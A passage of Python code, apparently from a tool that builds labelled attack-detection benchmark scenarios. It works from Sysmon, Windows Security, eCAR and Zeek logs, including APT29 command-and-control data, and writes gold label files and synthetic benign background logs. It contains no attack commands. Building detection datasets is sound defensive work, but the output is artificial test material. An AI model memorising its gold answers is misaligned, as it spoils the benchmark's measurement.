        win_pids: dict[tuple[str, str], list[tuple[float | None, str, bool, str, list[str]]]] = defaultdict(list)
        ecar_pids: dict[tuple[str, str], list[tuple[float | None, str, str, list[str]]]] = defaultdict(list)

        has_sysmon_guid_for_pid: set[tuple[str, str]] = set()
        for pid, (step, tas) in expanded.items():
            ev = ev_by_id.get(pid)
            if ev is None or ev.event_type not in SEED_PROCESS_TYPES:
                continue
            img_base = path_basename(ev.image_path)
            if img_base in OS_CONTAINER_BASENAMES:
                continue
            if ev.source_type == "sysmon" and ev.object_id:
                sysmon_guids.setdefault((ev.host, ev.object_id), (step, tas, img_base))
                if ev.pid and ev.pid not in ("0", "4"):
                    has_sysmon_guid_for_pid.add((ev.host, ev.pid))
            if ev.source_type == "ecar" and ev.object_id and ev.event_type == "eCAR:PROCESS:CREATE":
                ecar_oids.setdefault((ev.host, ev.object_id), (step, tas, img_base))

        for pid, (step, tas) in expanded.items():
            ev = ev_by_id.get(pid)
            if ev is None or ev.event_type not in SEED_PROCESS_TYPES:
                continue
            img_base = path_basename(ev.image_path)
            if img_base in OS_CONTAINER_BASENAMES:
                continue
            if not ev.pid or ev.pid in ("0", "4"):
                continue
            if ev.source_type in ("sysmon", "win_security"):
                win_pids[(ev.host, ev.pid)].append(
                    (ev.timestamp, img_base, (ev.host, ev.pid) in has_sysmon_guid_for_pid, step, tas)
                )
            elif ev.source_type == "ecar":
                ecar_pids[(ev.host, ev.pid)].append((ev.timestamp, img_base, step, tas))
        return sysmon_guids, ecar_oids, win_pids, ecar_pids

    _, _, win_pids_init, _ = _seed_tables()
    for ev in events:
        if ev.physical_id in expanded or ev.event_type not in ("Sysmon:1", "WinSec:4688"):
            continue
        cand_base = path_basename(ev.image_path)
        if not cand_base or cand_base in OS_CONTAINER_BASENAMES or not ev.pid or ev.pid in ("0", "4"):
            continue
        seeds = win_pids_init.get((ev.host, ev.pid))
        if not seeds:
            continue
        for s_ts, s_base, _, step, tas in seeds:
            if s_base and cand_base != s_base:
                continue
            if ev.timestamp is not None and s_ts is not None and abs(ev.timestamp - s_ts) > 15.0:
                continue
            _assign(ev.physical_id, step, tas)
            break

    sysmon_guids, ecar_oids, win_pids, ecar_pids = _seed_tables()

    for ev in events:
        if ev.physical_id in expanded:
            continue
        cand_base = path_basename(ev.image_path)
        if cand_base in OS_CONTAINER_BASENAMES:
            continue

        if ev.event_type in LIFECYCLE_SYSMON_TYPES:
            if ev.object_id and (ev.host, ev.object_id) in sysmon_guids:
                step, tas, _ = sysmon_guids[(ev.host, ev.object_id)]
                _assign(ev.physical_id, step, tas)
                continue
            if ev.pid and ev.pid not in ("0", "4"):
                for s_ts, s_base, has_guid, step, tas in win_pids.get((ev.host, ev.pid), ()):
                    if has_guid and (not cand_base or not s_base or cand_base != s_base):
                        continue
                    if cand_base and s_base and cand_base != s_base:
                        continue
                    if ev.timestamp is not None and s_ts is not None and not (s_ts - 15.0 <= ev.timestamp <= s_ts + 300.0):
                        continue
                    _assign(ev.physical_id, step, tas)
                    break
            continue

        if ev.event_type == "WinSec:4689":
            if ev.pid and ev.pid not in ("0", "4"):
                for s_ts, s_base, _, step, tas in win_pids.get((ev.host, ev.pid), ()):
                    if cand_base and s_base and cand_base != s_base:
                        continue
                    if ev.timestamp is not None and s_ts is not None and not (s_ts - 15.0 <= ev.timestamp <= s_ts + 300.0):
                        continue
                    _assign(ev.physical_id, step, tas)
                    break
            continue

        if ev.event_type in LIFECYCLE_ECAR_TYPES:
            if ev.event_type == "eCAR:PROCESS:TERMINATE" and ev.object_id and (ev.host, ev.object_id) in ecar_oids:
                step, tas, _ = ecar_oids[(ev.host, ev.object_id)]
                _assign(ev.physical_id, step, tas)
                continue
            if ev.actor_id and (ev.host, ev.actor_id) in ecar_oids:
                step, tas, _ = ecar_oids[(ev.host, ev.actor_id)]
                _assign(ev.physical_id, step, tas)
                continue
            if ev.pid and ev.pid not in ("0", "4"):
                for s_ts, s_base, step, tas in ecar_pids.get((ev.host, ev.pid), ()):
                    if cand_base and s_base and cand_base != s_base:
                        continue
                    if ev.timestamp is not None and s_ts is not None and not (s_ts - 15.0 <= ev.timestamp <= s_ts + 300.0):
                        continue
                    _assign(ev.physical_id, step, tas)
                    break

    uid_map: dict[str, tuple[str, list[str]]] = {}
    fuid_map: dict[str, tuple[str, list[str]]] = {}
    fp_map: dict[str, tuple[str, list[str]]] = {}
    tuple5_map: dict[tuple[str, str, str, str], tuple[str, list[str]]] = {}

    def _harvest_zeek_keys(raw: dict[str, Any], step: str, tas: list[str]) -> None:
        uid = str(raw.get("uid") or "").strip()
        if uid:
            uid_map.setdefault(uid, (step, tas))
        for cu in raw.get("conn_uids") or ():
            cus = str(cu).strip()
            if cus:
                uid_map.setdefault(cus, (step, tas))
        for fk in ("fuid", "id"):
            fv = str(raw.get(fk) or "").strip()
            if fv:
                fuid_map.setdefault(fv, (step, tas))
        for flk in ("orig_fuids", "resp_fuids", "fuids", "cert_chain_fuids"):
            for fv in raw.get(flk) or ():
                fvs = str(fv).strip()
                if fvs:
                    fuid_map.setdefault(fvs, (step, tas))
        for fp in raw.get("cert_chain_fps") or ():
            fps = str(fp).strip().lower()
            if fps:
                fp_map.setdefault(fps, (step, tas))
        fp_single = str(raw.get("fingerprint") or "").strip().lower()
        if fp_single:
            fp_map.setdefault(fp_single, (step, tas))
        oh = str(raw.get("id.orig_h") or "").strip()
        op = str(raw.get("id.orig_p") or "").strip()
        rh = str(raw.get("id.resp_h") or "").strip()
        rp = str(raw.get("id.resp_p") or "").strip()
        if oh and op and rh and rp:
            tuple5_map.setdefault((oh, op, rh, rp), (step, tas))
            tuple5_map.setdefault((rh, rp, oh, op), (step, tas))

    for pid, (step, tas) in list(expanded.items()):
        z_entry = zeek_raw_by_pid.get(pid)
        if z_entry is not None:
            _harvest_zeek_keys(z_entry[1], step, tas)

    if zeek_rules:
        for pid, (zfile, raw) in zeek_raw_by_pid.items():
            if zfile not in ZEEK_EXPAND_FILES:
                continue
            for rfn in zeek_rules:
                res = rfn(zfile, raw)
                if res is not None:
                    step, tas = res
                    _assign(pid, step, tas)
                    _harvest_zeek_keys(raw, step, tas)
                    break

    for _ in range(3):
        changed = False
        for pid, (zfile, raw) in zeek_raw_by_pid.items():
            if zfile not in ZEEK_EXPAND_FILES or pid in expanded:
                continue
            hit: tuple[str, list[str]] | None = None
            uid = str(raw.get("uid") or "").strip()
            if uid and uid in uid_map:
                hit = uid_map[uid]
            if hit is None:
                for cu in raw.get("conn_uids") or ():
                    cus = str(cu).strip()
                    if cus in uid_map:
                        hit = uid_map[cus]
                        break
            if hit is None:
                oh = str(raw.get("id.orig_h") or "").strip()
                op = str(raw.get("id.orig_p") or "").strip()
                rh = str(raw.get("id.resp_h") or "").strip()
                rp = str(raw.get("id.resp_p") or "").strip()
                if oh and op and rh and rp and (oh, op, rh, rp) in tuple5_map:
                    hit = tuple5_map[(oh, op, rh, rp)]
            if hit is None and zfile in ("pe.json", "x509.json", "files.json"):
                fid = str(raw.get("id") or raw.get("fuid") or "").strip()
                if fid and fid in fuid_map:
                    hit = fuid_map[fid]
            if hit is None and zfile == "x509.json":
                fp = str(raw.get("fingerprint") or "").strip().lower()
                if fp and fp in fp_map:
                    hit = fp_map[fp]
            if hit is not None:
                _assign(pid, hit[0], hit[1])
                _harvest_zeek_keys(raw, hit[0], hit[1])
                changed = True
        if not changed:
            break

    return expanded, ordered_steps


class ScenarioWriter:
    def __init__(self, dest_dir: Path, name: str, split: str, provenance: str) -> None:
        self.dest_dir = dest_dir
        self.name = name
        self.split = split
        self.provenance = provenance
        self._records: dict[str, list[tuple[str, str]]] = defaultdict(list)
        self._gold_map: dict[str, tuple[str, list[str]]] = {}
        self._zeek_raw_by_pid: dict[str, tuple[str, dict[str, Any]]] = {}
        self._zeek_rules: list[ZeekRuleFn] = []
        self._seq: dict[str, int] = defaultdict(int)
        self._step_order: list[str] = []

    def add_zeek_rule(self, rule_fn: ZeekRuleFn) -> None:
        self._zeek_rules.append(rule_fn)

    def add(
        self,
        rel_fp: str,
        payload: str,
        *,
        step: str | None = None,
        tactics: list[str] | tuple[str, ...] | None = None,
        zeek_raw: dict[str, Any] | None = None,
    ) -> str:
        norm = rel_fp.replace("\\", "/")
        if not is_official_relpath(norm):
            raise ValueError(f"Non-official log path rejected: {norm}")
        self._seq[norm] += 1
        pid = det_pid(f"{self.name}:{norm}:{self._seq[norm]}")
        self._records[norm].append((pid, payload))
        fname = norm.rsplit("/", 1)[-1]
        if zeek_raw is not None:
            self._zeek_raw_by_pid[pid] = (fname, zeek_raw)
        elif fname in OFFICIAL_ZEEK_FILES:
            with contextlib.suppress(json.JSONDecodeError):
                obj = json.loads(payload)
                if isinstance(obj, dict):
                    self._zeek_raw_by_pid[pid] = (fname, obj)
        if step or tactics:
            if not step or not tactics:
                raise ValueError(f"Gold record in {self.name} must specify both step and tactics")
            if step not in self._step_order:
                self._step_order.append(step)
            if pid not in self._gold_map:
                self._gold_map[pid] = (step, list(dict.fromkeys(tactics)))
            else:
                prev_step, prev_tas = self._gold_map[pid]
                self._gold_map[pid] = (prev_step, list(dict.fromkeys([*prev_tas, *tactics])))
        return pid

    def add_bulk(self, rel_fp: str, payloads: list[str]) -> None:
        for p in payloads:
            self.add(rel_fp, p)

    def add_bash_entry(
        self,
        rel_fp: str,
        ts: float,
        cmd: str,
        *,
        step: str | None = None,
        tactics: list[str] | tuple[str, ...] | None = None,
    ) -> str:
        entry = f"#{int(ts)}\n{cmd}"
        return self.add(rel_fp, entry, step=step, tactics=tactics)

    def finalize(self) -> dict[str, Any]:
        if self.dest_dir.exists():
            shutil.rmtree(self.dest_dir)
        self.dest_dir.mkdir(parents=True, exist_ok=True)

        label_index: dict[str, dict[str, Any]] = {}
        file_counts: dict[str, int] = {}

        for rel_fp in sorted(self._records.keys()):
            items = self._records[rel_fp]
            if not items:
                continue
            out_path = self.dest_dir / rel_fp
            out_path.parent.mkdir(parents=True, exist_ok=True)
            if rel_fp.endswith(".xml"):
                with out_path.open("w", encoding="utf-8", newline="\n") as f:
                    f.write('<?xml version="1.0" encoding="utf-8"?>\n<Events>\n')
                    for idx, (pid, payload) in enumerate(items, 1):
                        f.write(payload.strip() + "\n")
                        label_index[pid] = {"linenumber": idx, "filepath": rel_fp}
                    f.write("</Events>\n")
            elif rel_fp.endswith(".bash_history"):
                with out_path.open("w", encoding="utf-8", newline="\n") as f:
                    for idx, (pid, payload) in enumerate(items, 1):
                        f.write(payload.rstrip("\n") + "\n")
                        label_index[pid] = {"linenumber": idx, "filepath": rel_fp}
            else:
                with out_path.open("w", encoding="utf-8", newline="\n") as f:
                    for idx, (pid, payload) in enumerate(items, 1):
                        f.write(payload.replace("\r", " ").replace("\n", " ") + "\n")
                        label_index[pid] = {"linenumber": idx, "filepath": rel_fp}
            file_counts[rel_fp] = len(items)

        index_path = self.dest_dir / "Label_Index.json"
        index_path.write_text(
            json.dumps(label_index, ensure_ascii=False, indent=2) + "\n",
            encoding="utf-8",
        )

        term_gold = 0
        if self._gold_map or self._zeek_rules:
            events = list(iter_normalized_events(index_path, self.dest_dir / "data"))
            expanded_map, ordered_step_keys = expand_attack_lifecycle(
                events,
                self._zeek_raw_by_pid,
                self._gold_map,
                self._zeek_rules,
                self._step_order,
            )
            ev_order = [ev.physical_id for ev in events if ev.physical_id in expanded_map]
            ev_types = {ev.physical_id: ev.event_type for ev in events}
            term_gold = sum(1 for pid in ev_order if ev_types.get(pid) in TERM_EVENT_TYPES)
        else:
            expanded_map = {}
            ordered_step_keys = []
            ev_order = []

        gold_steps_by_key: dict[str, list[str]] = defaultdict(list)
        gold_tas: dict[str, list[str]] = defaultdict(list)
        gold_set: list[str] = []

        for pid in ev_order:
            step, tas = expanded_map[pid]
            gold_set.append(pid)
            gold_steps_by_key[step].append(pid)
            for ta in tas:
                if pid not in gold_tas[ta]:
                    gold_tas[ta].append(pid)

        ordered_steps: dict[str, list[str]] = {}
        step_idx = 0
        for key in ordered_step_keys:
            if gold_steps_by_key.get(key):
                step_idx += 1
                ordered_steps[f"S{step_idx}"] = gold_steps_by_key[key]

        ta_doc = {ta: gold_tas[ta] for ta in sorted(gold_tas.keys())}
        step_union = set().union(*ordered_steps.values()) if ordered_steps else set()
        ta_union = set().union(*ta_doc.values()) if ta_doc else set()
        if step_union != set(gold_set) or ta_union != set(gold_set):
            raise RuntimeError(
                f"Label invariant violated in {self.name}: gold={len(gold_set)}, "
                f"steps={len(step_union)}, tas={len(ta_union)}"
            )

        label_doc = {
            "ta_physical_ids": ta_doc,
            "physical_id_set": gold_set,
            "storyline_attack_steps": ordered_steps,
        }
        (self.dest_dir / "Label.json").write_text(
            json.dumps(label_doc, ensure_ascii=False, indent=2) + "\n",
            encoding="utf-8",
        )
        return {
            "scenario": self.name,
            "split": self.split,
            "provenance": self.provenance,
            "total_records": len(label_index),
            "gold_records": len(gold_set),
            "terminate_gold": term_gold,
            "terminate_pct": round((100.0 * term_gold / len(gold_set)), 1) if gold_set else 0.0,
            "steps": len(ordered_steps),
            "tactics": sorted(ta_doc.keys()),
            "files": file_counts,
        }


def _select_representative_indices(n: int, *, head: int, mid: int, tail: int) -> set[int]:
    if n <= head + mid + tail:
        return set(range(n))
    chosen: set[int] = set(range(head)) | set(range(n - tail, n))
    inner_start = head
    inner_end = n - tail
    inner_len = inner_end - inner_start
    if mid > 0 and inner_len > 0:
        for k in range(mid):
            chosen.add(inner_start + int((k + 1) * inner_len / (mid + 1)))
    return chosen


SYSMON11_BOILERPLATE_SUBSTRS = (
    "__psscriptpolicytest_",
    "\\temp\\_mei",
    "\\appdata\\local\\microsoft\\clr_v4.0",
    "\\windows\\powershell\\moduleanalysiscache",
    "\\windows\\powershell\\startupprofiledata-",
    "\\windows\\schcache\\",
    "\\recent\\customdestinations\\",
    "\\microsoft\\crypto\\rsa\\",
)
SYSMON11_TEMP_SCRATCH_EXTS = (".cmdline", ".err", ".out", ".tmp")


def _is_apt29_sysmon11_boilerplate(target_filename: str) -> bool:
    tfn = target_filename.strip().lower()
    if not tfn:
        return False
    if any(tok in tfn for tok in SYSMON11_BOILERPLATE_SUBSTRS):
        return True
    return "\\temp\\" in tfn and tfn.endswith(SYSMON11_TEMP_SCRATCH_EXTS)


def _apt29_http_dedup_sig(
    oh: str,
    rh: str,
    rp: str,
    method: str,
    uri: str,
    status_code: str,
) -> tuple[str, str, str, str, str]:
    if status_code.startswith(("3", "4")):
        return (oh, rh, rp, "ERR", f"status:{status_code}")
    return (oh, rh, rp, method, f"{uri}|{status_code}")


def thin_apt29_host_records(
    recs: list[dict[str, Any]],
    *,
    sysmon3_head: int = 1,
    sysmon3_mid: int = 1,
    sysmon3_tail: int = 1,
    burst_head: int = 1,
    burst_tail: int = 1,
) -> list[dict[str, Any]]:
    filtered: list[dict[str, Any]] = []
    for obj in recs:
        ch_low = str(obj.get("Channel") or "").lower()
        eid = str(obj.get("EventID") or "")
        if "sysmon" in ch_low and eid in ("17", "18"):
            pipe = str(obj.get("PipeName") or "").strip().lower()
            if "anonymous pipe" in pipe:
                continue
        if (
            "sysmon" in ch_low
            and eid == "11"
            and _is_apt29_sysmon11_boilerplate(str(obj.get("TargetFilename") or ""))
        ):
            continue
        filtered.append(obj)

    sys3_max = sysmon3_head + sysmon3_mid + sysmon3_tail
    burst_max = burst_head + burst_tail
    sys3_groups: dict[tuple[str, str, str, str], list[int]] = defaultdict(list)
    pipe18_groups: dict[tuple[str, str, str], list[int]] = defaultdict(list)
    sec5145_groups: dict[tuple[str, str, str], list[int]] = defaultdict(list)

    for idx, obj in enumerate(filtered):
        ch_low = str(obj.get("Channel") or "").lower()
        eid = str(obj.get("EventID") or "")
        host = str(obj.get("Hostname") or obj.get("Computer") or "").strip().lower()
        if "sysmon" in ch_low and eid == "3":
            proc_key = str(obj.get("ProcessGuid") or obj.get("ProcessId") or "").strip().lower()
            dst_ip = str(obj.get("DestinationIp") or "").strip()
            dst_port = str(obj.get("DestinationPort") or "").strip()
            if proc_key and dst_ip:
                sys3_groups[(host, proc_key, dst_ip, dst_port)].append(idx)
        elif "sysmon" in ch_low and eid == "18":
            img = path_basename(str(obj.get("Image") or ""))
            pipe = str(obj.get("PipeName") or "").strip().lower()
            if img and pipe:
                pipe18_groups[(host, img, pipe)].append(idx)
        elif ch_low == "security" and eid == "5145":
            share = str(obj.get("ShareName") or "").strip().lower()
            rel_t = str(obj.get("RelativeTargetName") or "").strip().lower()
            if rel_t:
                sec5145_groups[(host, share, rel_t)].append(idx)

    drop_indices: set[int] = set()
    for idxs in sys3_groups.values():
        if len(idxs) <= sys3_max:
            continue
        keep_pos = _select_representative_indices(
            len(idxs), head=sysmon3_head, mid=sysmon3_mid, tail=sysmon3_tail
        )
        for pos, rec_idx in enumerate(idxs):
            if pos not in keep_pos:
                drop_indices.add(rec_idx)

    for grp in (pipe18_groups, sec5145_groups):
        for idxs in grp.values():
            if len(idxs) <= burst_max:
                continue
            keep_pos = _select_representative_indices(len(idxs), head=burst_head, mid=0, tail=burst_tail)
            for pos, rec_idx in enumerate(idxs):
                if pos not in keep_pos:
                    drop_indices.add(rec_idx)

    if not drop_indices:
        return filtered
    return [obj for idx, obj in enumerate(filtered) if idx not in drop_indices]


def thin_zeek_c2_sessions(
    streams: dict[str, list[dict[str, Any]]],
    *,
    target_ips: set[str],
    target_ports: set[str] | None = None,
    head: int = 3,
    mid: int = 2,
    tail: int = 2,
) -> dict[str, list[dict[str, Any]]]:
    max_keep = head + mid + tail
    conns = streams.get("conn.json", [])
    ssls = streams.get("ssl.json", [])
    https = streams.get("http.json", [])
    files = streams.get("files.json", [])
    pes = streams.get("pe.json", [])
    x509s = streams.get("x509.json", [])

    pe_fuids = {str(it.get("id") or "").strip() for it in pes if it.get("id")}
    x509_by_id: dict[str, tuple[str, str]] = {}
    x509_by_fp: dict[str, tuple[str, str]] = {}
    for it in x509s:
        sig = (
            str(it.get("fingerprint") or it.get("certificate_serial") or it.get("certificate.serial") or "").strip().lower(),
            str(it.get("certificate_subject") or it.get("certificate.subject") or "").strip().lower(),
        )
        xid = str(it.get("id") or "").strip()
        xfp = str(it.get("fingerprint") or "").strip().lower()
        if xid:
            x509_by_id[xid] = sig
        if xfp:
            x509_by_fp[xfp] = sig

    uid_has_pe: set[str] = set()
    uid_x509_sigs: dict[str, set[tuple[str, str]]] = defaultdict(set)
    for it in files:
        fuid = str(it.get("fuid") or "").strip()
        cuids = [str(u).strip() for u in (it.get("conn_uids") or ()) if str(u).strip()]
        if it.get("uid"):
            cuids.append(str(it["uid"]).strip())
        if fuid in pe_fuids:
            uid_has_pe.update(cuids)
        if fuid in x509_by_id:
            for u in cuids:
                uid_x509_sigs[u].add(x509_by_id[fuid])

    for it in ssls:
        uid = str(it.get("uid") or "").strip()
        if not uid:
            continue
        for f in it.get("cert_chain_fuids") or ():
            fs = str(f).strip()
            if fs in x509_by_id:
                uid_x509_sigs[uid].add(x509_by_id[fs])
        for fp in it.get("cert_chain_fps") or ():
            fps = str(fp).strip().lower()
            if fps in x509_by_fp:
                uid_x509_sigs[uid].add(x509_by_fp[fps])

    uid_http_sigs: dict[str, set[tuple[str, str, str, str, str]]] = defaultdict(set)
    for it in https:
        uid = str(it.get("uid") or "").strip()
        if not uid:
            continue
        uid_http_sigs[uid].add(
            _apt29_http_dedup_sig(
                str(it.get("id.orig_h") or "").strip(),
                str(it.get("id.resp_h") or "").strip(),
                str(it.get("id.resp_p") or "").strip(),
                str(it.get("method") or "").strip().upper(),
                str(it.get("uri") or "").strip(),
                str(it.get("status_code") or "").strip(),
            )
        )

    groups: dict[tuple[str, str, str], list[tuple[float, str]]] = defaultdict(list)
    seen_group_uid: set[tuple[str, str, str, str]] = set()
    for it in conns:
        uid = str(it.get("uid") or "").strip()
        oh = str(it.get("id.orig_h") or "").strip()
        rh = str(it.get("id.resp_h") or "").strip()
        rp = str(it.get("id.resp_p") or "").strip()
        if not uid:
            continue
        in_scope = oh in target_ips or rh in target_ips or (target_ports is not None and rp in target_ports)
        if not in_scope:
            continue
        gkey = (oh, rh, rp)
        ukey = (oh, rh, rp, uid)
        if ukey in seen_group_uid:
            continue
        seen_group_uid.add(ukey)
        ts = parse_ts_any(it.get("ts")) or 0.0
        groups[gkey].append((ts, uid))

    dropped_uids: set[str] = set()
    for _, entries in groups.items():
        if len(entries) <= max_keep:
            continue
        entries.sort(key=lambda item: (item[0], item[1]))
        ordered_uids = [u for _, u in entries]
        must_keep: set[str] = set()
        seen_http_sig: set[tuple[str, str, str, str, str]] = set()
        seen_x509_sig: set[tuple[str, str]] = set()
        for u in ordered_uids:
            if u in uid_has_pe:
                must_keep.add(u)
            for hsig in sorted(uid_http_sigs.get(u, ())):
                if hsig not in seen_http_sig:
                    seen_http_sig.add(hsig)
                    must_keep.add(u)
            for xsig in sorted(uid_x509_sigs.get(u, ())):
                if xsig not in seen_x509_sig:
                    seen_x509_sig.add(xsig)
                    must_keep.add(u)
        rep_pos = _select_representative_indices(len(ordered_uids), head=head, mid=mid, tail=tail)
        kept_uids = set(must_keep) | {ordered_uids[p] for p in rep_pos}
        for u in ordered_uids:
            if u not in kept_uids:
                dropped_uids.add(u)

    kept_https: list[dict[str, Any]] = []
    seen_c2_http_sig: set[tuple[str, str, str, str, str]] = set()
    kept_http_fuids: set[str] = set()
    dropped_http_fuids: set[str] = set()
    for it in https:
        uid = str(it.get("uid") or "").strip()
        if uid in dropped_uids:
            continue
        oh = str(it.get("id.orig_h") or "").strip()
        rh = str(it.get("id.resp_h") or "").strip()
        rp = str(it.get("id.resp_p") or "").strip()
        row_fuids = [
            str(fv).strip()
            for fk in ("orig_fuids", "resp_fuids")
            for fv in (it.get(fk) or ())
            if str(fv).strip()
        ]
        mimes = " ".join(
            str(m).lower()
            for mk in ("orig_mime_types", "resp_mime_types")
            for m in (it.get(mk) or ())
        )
        status_s = str(it.get("status_code") or "").strip()
        is_special = any(f in pe_fuids for f in row_fuids) or (
            status_s.startswith("2") and "dosexec" in mimes
        )
        if oh in target_ips or rh in target_ips:
            hsig = _apt29_http_dedup_sig(
                oh,
                rh,
                rp,
                str(it.get("method") or "").strip().upper(),
                str(it.get("uri") or "").strip(),
                status_s,
            )
            if not is_special and hsig in seen_c2_http_sig:
                dropped_http_fuids.update(row_fuids)
                continue
            seen_c2_http_sig.add(hsig)
        kept_https.append(it)
        kept_http_fuids.update(row_fuids)

    dropped_http_fuids -= kept_http_fuids | pe_fuids

    kept_conns = [it for it in conns if str(it.get("uid") or "").strip() not in dropped_uids]
    kept_ssls = [it for it in ssls if str(it.get("uid") or "").strip() not in dropped_uids]

    kept_files: list[dict[str, Any]] = []
    for it in files:
        fuid = str(it.get("fuid") or "").strip()
        if fuid and fuid in dropped_http_fuids:
            continue
        cuids = [str(u).strip() for u in (it.get("conn_uids") or ()) if str(u).strip()]
        if it.get("uid"):
            cuids.append(str(it["uid"]).strip())
        if cuids and all(u in dropped_uids for u in cuids):
            continue
        kept_files.append(it)

    surviving_fuids: set[str] = set(pe_fuids)
    for it in kept_files:
        fuid = str(it.get("fuid") or "").strip()
        if fuid:
            surviving_fuids.add(fuid)
    for it in kept_ssls:
        for f in it.get("cert_chain_fuids") or ():
            fs = str(f).strip()
            if fs:
                surviving_fuids.add(fs)
    for it in kept_https:
        for fk in ("orig_fuids", "resp_fuids"):
            for f in it.get(fk) or ():
                fs = str(f).strip()
                if fs:
                    surviving_fuids.add(fs)

    surviving_fps: set[str] = set()
    for it in kept_ssls:
        for fp in it.get("cert_chain_fps") or ():
            fps = str(fp).strip().lower()
            if fps:
                surviving_fps.add(fps)

    kept_x509s: list[dict[str, Any]] = []
    for it in x509s:
        xid = str(it.get("id") or "").strip()
        xfp = str(it.get("fingerprint") or "").strip().lower()
        if xid:
            if xid not in surviving_fuids:
                continue
        elif xfp and surviving_fps and xfp not in surviving_fps:
            continue
        kept_x509s.append(it)

    out = dict(streams)
    if "conn.json" in out:
        out["conn.json"] = kept_conns
    if "ssl.json" in out:
        out["ssl.json"] = kept_ssls
    if "http.json" in out:
        out["http.json"] = kept_https
    if "files.json" in out:
        out["files.json"] = kept_files
    if "x509.json" in out:
        out["x509.json"] = kept_x509s
    return out


def emit_otrf_records(
    writer: ScenarioWriter,
    recs: list[dict[str, Any]],
    *,
    tag_fn: Callable[[dict[str, Any]], tuple[str, list[str]] | None],
    drop_fn: Callable[[dict[str, Any]], bool] | None = None,
    host_map: dict[str, str] | None = None,
    target_base_ts: float | None = None,
    max_bg_per_stream: int = 12000,
) -> int:
    if not recs:
        return 0
    first_ts = parse_ts_any(recs[0].get("TimeCreated") or recs[0].get("@timestamp")) or 1700000000.0
    ts_offset = (target_base_ts - first_ts) if target_base_ts is not None else 0.0
    host_repls = build_host_replacements(host_map)

    staged: list[tuple[int, str, str, dict[str, Any], tuple[str, list[str]] | None, bool]] = []
    routine_indices: dict[tuple[str, str], list[int]] = defaultdict(list)

    for obj in recs:
        if drop_fn is not None and drop_fn(obj):
            continue
        ch_low = str(obj.get("Channel") or "").lower()
        try:
            eid = int(str(obj.get("EventID") or ""))
        except ValueError:
            continue
        if is_filtered_noise_xml(ch_low, eid):
            continue
        raw_host = str(obj.get("Hostname") or obj.get("Computer") or "HOST-01").strip() or "HOST-01"
        mapped_host = host_map.get(raw_host, host_map.get(raw_host.split(".")[0], raw_host)) if host_map else raw_host
        stream = "windows_event_sysmon.xml" if "sysmon" in ch_low else "windows_event_security.xml"
        label = tag_fn(obj)
        keep_always = label is not None or is_preserved_lifecycle_otrf(ch_low, eid)
        idx = len(staged)
        staged.append((idx, mapped_host, stream, obj, label, keep_always))
        if not keep_always:
            routine_indices[(mapped_host, stream)].append(idx)

    selected_routine: set[int] = set()
    for _, idxs in routine_indices.items():
        if len(idxs) <= max_bg_per_stream:
            selected_routine.update(idxs)
        else:
            step = len(idxs) / max_bg_per_stream
            for i in range(max_bg_per_stream):
                selected_routine.add(idxs[int(i * step)])

    gold_hits = 0
    rec_seq = 0
    for idx, mapped_host, _, obj, label, keep_always in staged:
        if not keep_always and idx not in selected_routine:
            continue
        rec_seq += 1
        conv = otrf_obj_to_xml(
            obj,
            record_id=rec_seq,
            ts_offset=ts_offset,
            host_override=mapped_host,
            host_replacements=host_repls,
        )
        if conv is None:
            continue
        host, stream, _, xml_s = conv
        rel_fp = f"data/{host}/{stream}"
        if label is not None:
            writer.add(rel_fp, xml_s, step=label[0], tactics=label[1])
            gold_hits += 1
        else:
            writer.add(rel_fp, xml_s)
    return gold_hits


def emit_otrf_archive(
    writer: ScenarioWriter,
    zip_name: str,
    *,
    tag_fn: Callable[[dict[str, Any]], tuple[str, list[str]] | None],
    drop_fn: Callable[[dict[str, Any]], bool] | None = None,
    host_map: dict[str, str] | None = None,
    target_base_ts: float | None = None,
    max_bg_per_stream: int = 12000,
) -> int:
    recs = load_otrf_records(zip_name)
    return emit_otrf_records(
        writer,
        recs,
        tag_fn=tag_fn,
        drop_fn=drop_fn,
        host_map=host_map,
        target_base_ts=target_base_ts,
        max_bg_per_stream=max_bg_per_stream,
    )


def _is_lab_setup_1102(obj: dict[str, Any]) -> bool:
    return str(obj.get("EventID") or "") == "1102"


def load_cyberclear_linux_bg(target_base_ts: float) -> tuple[list[str], list[str]]:
    syslogs: list[str] = []
    web_logs: list[str] = []
    for sample, rel in (
        ("cyberclear-sample-002", "data/videoserver/syslog.log"),
        ("cyberclear-sample-004", "data/videoserver/syslog.log"),
        ("cyberclear-sample-011", "data/reposerver/syslog.log"),
        ("cyberclear-sample-019", "data/client/syslog.log"),
    ):
        p = EXTERNAL_SCENARIOS / sample / rel
        if p.is_file():
            for line in p.read_text(encoding="utf-8", errors="replace").splitlines():
                line = line.strip()
                if line and "promiscuous" not in line.lower() and "auditf" not in line.lower():
                    syslogs.append(line)
    for i in range(600):
        ts = target_base_ts + i * 11.3
        if i % 4 == 0:
            syslogs.append(
                f"<78>1 {fmt_syslog_ts(ts)} srv-lnx-01 CRON {12000 + i} - - (root) CMD (command -v debian-sa1 > /dev/null && debian-sa1 1 1)"
            )
        elif i % 4 == 1:
            syslogs.append(
                f"<30>1 {fmt_syslog_ts(ts)} srv-lnx-01 systemd 1 - - Started Session {400 + i} of user ops."
            )
        elif i % 4 == 2:
            syslogs.append(
                f"<30>1 {fmt_syslog_ts(ts)} srv-lnx-01 sshd {14000 + i} - - Accepted publickey for deploy from 10.42.10.12 port {51000 + i} ssh2"
            )
        else:
            syslogs.append(
                f"<30>1 {fmt_syslog_ts(ts)} srv-lnx-01 rsyslogd 912 - - action 'fwd-siem' resumed, queue size 0"
            )
    paths = ("/", "/healthz", "/api/v1/status", "/assets/app.js", "/assets/logo.png", "/login", "/docs", "/metrics")
    for i in range(500):
        ts = target_base_ts + i * 9.7
        ip = f"10.42.20.{10 + (i % 40)}"
        path = paths[i % len(paths)]
        web_logs.append(
            f'{ip} - - [{fmt_clf_ts(ts)}] "GET {path} HTTP/1.1" 200 {1024 + (i * 37) % 18000} "-" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36"'
        )
    return syslogs, web_logs


def extract_cyberclear_execves(sample: str) -> list[dict[str, Any]]:
    d = EXTERNAL_SCENARIOS / sample
    seen: set[tuple[str, str, str]] = set()
    out: list[dict[str, Any]] = []
    for ev in iter_normalized_events(d / "Label_Index.json", d / "data"):
        if not ev.filepath.endswith("audit.log"):
            continue
        if not ev.command_line:
            continue
        key = (ev.host, ev.pid, ev.command_line)
        if key in seen:
            continue
        seen.add(key)
        out.append(
            {
                "ts": ev.timestamp or 1765000000.0,
                "host": ev.host or "linux-srv",
                "user": ev.user or "root",
